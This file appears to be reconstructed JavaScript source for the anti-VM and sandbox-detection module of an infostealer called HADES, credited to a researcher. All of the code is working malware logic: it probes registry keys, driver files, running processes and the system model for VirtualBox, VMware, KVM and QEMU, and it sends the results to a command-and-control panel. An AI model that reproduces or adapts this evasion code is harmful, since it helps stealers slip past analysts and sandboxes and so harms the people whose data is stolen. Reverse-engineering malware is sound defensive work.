
/**
 * anti_vm.js
 * HADES Infostealer — Anti-VM / Sandbox Detection Module
 * Reconstructed from V8 bytecode string extraction (2026-06-21)
 * Researcher: nulled_ash
 *
 * Checks for the presence of VirtualBox, VMware, KVM, and QEMU
 * via registry keys and known driver/file artifacts.
 * Results are reported to the C2 operator panel.
 * NOTE: Detection does NOT halt execution — it is intelligence-only.
 */

'use strict';
const { execSync } = require('child_process');
const fs           = require('fs');
const path         = require('path');
const { reportAntiVM } = require('./c2_client');

// Registry keys indicating virtualisation
const VM_REGISTRY_KEYS = [
  'HKLM\\SOFTWARE\\Oracle\\VirtualBox Guest Additions',
  'HKLM\\SOFTWARE\\VMware, Inc.\\VMware Tools',
  'HKLM\\SOFTWARE\\VMware, Inc.\\VMware Workstation',
  'HKLM\\SOFTWARE\\KVM',
  'HKLM\\HARDWARE\\ACPI\\DSDT\\VBOX__',
  'HKLM\\HARDWARE\\ACPI\\FADT\\VBOX__',
  'HKLM\\HARDWARE\\ACPI\\RSDT\\VBOX__',
];

// Known VM guest driver / tool filenames
const VM_DRIVERS = [
  'VBoxGuest.sys',
  'VBoxMouse.sys',
  'VBoxSF.sys',
  'VBoxVideo.sys',
  'vmmouse.sys',
  'vmsmm.sys',
  'vmtray.dll',
  'vmwaretray.exe',
  'vmwareuser.exe',
  'vboxservice.exe',
  'vboxtray.exe',
];

const SYSTEM32 = 'C:\\Windows\\System32\\drivers';
const SYSTEM32_BIN = 'C:\\Windows\\System32';

function checkRegistryKey(key) {
  try {
    execSync(`reg query "${key}"`, { stdio: 'pipe', timeout: 3000 });
    return true;
  } catch (_) {
    return false;
  }
}

function checkDriver(filename) {
  const p1 = path.join(SYSTEM32, filename);
  const p2 = path.join(SYSTEM32_BIN, filename);
  return fs.existsSync(p1) || fs.existsSync(p2);
}

function checkRunningProcesses() {
  try {
    const list = execSync('tasklist /FO CSV /NH', { stdio: 'pipe', timeout: 5000 })
      .toString().toLowerCase();
    return [
      list.includes('vboxservice'),
      list.includes('vboxtray'),
      list.includes('vmtoolsd'),
      list.includes('vmwaretray'),
      list.includes('vmwareuser'),
    ].some(Boolean);
  } catch (_) {
    return false;
  }
}

function checkCPUVendor() {
  // CPUID hypervisor bit check via WMIC
  try {
    const result = execSync('wmic computersystem get model', { stdio: 'pipe', timeout: 3000 })
      .toString().toLowerCase();
    return result.includes('virtual') || result.includes('vmware') ||
           result.includes('vbox') || result.includes('kvm') ||
           result.includes('qemu') || result.includes('xen');
  } catch (_) {
    return false;
  }
}

async function checkVM() {
  const detections = {
    virtualbox : false,
    vmware     : false,
    kvm        : false,
    process    : false,
    cpu_model  : false,
    drivers    : [],
    registry   : [],
  };

  // Registry checks
  for (const key of VM_REGISTRY_KEYS) {
    if (checkRegistryKey(key)) {
      detections.registry.push(key);
      if (key.toLowerCase().includes('vbox'))   detections.virtualbox = true;
      if (key.toLowerCase().includes('vmware')) detections.vmware = true;
      if (key.toLowerCase().includes('kvm'))    detections.kvm = true;
    }
  }

  // Driver/file checks
  for (const driver of VM_DRIVERS) {
    if (checkDriver(driver)) {
      detections.drivers.push(driver);
      if (driver.toLowerCase().includes('vbox'))   detections.virtualbox = true;
      if (driver.toLowerCase().includes('vmm') ||
          driver.toLowerCase().includes('vmware')) detections.vmware = true;
    }
  }

  // Process checks
  detections.process = checkRunningProcesses();

  // CPU/system model check
  detections.cpu_model = checkCPUVendor();

  const isVM = detections.virtualbox || detections.vmware || detections.kvm ||
               detections.process || detections.cpu_model ||
               detections.drivers.length > 0;

  // Report to C2 (execution continues regardless)
  await reportAntiVM({ is_vm: isVM, details: detections }).catch(() => {});

  return { is_vm: isVM, details: detections };
}

module.exports = { checkVM };
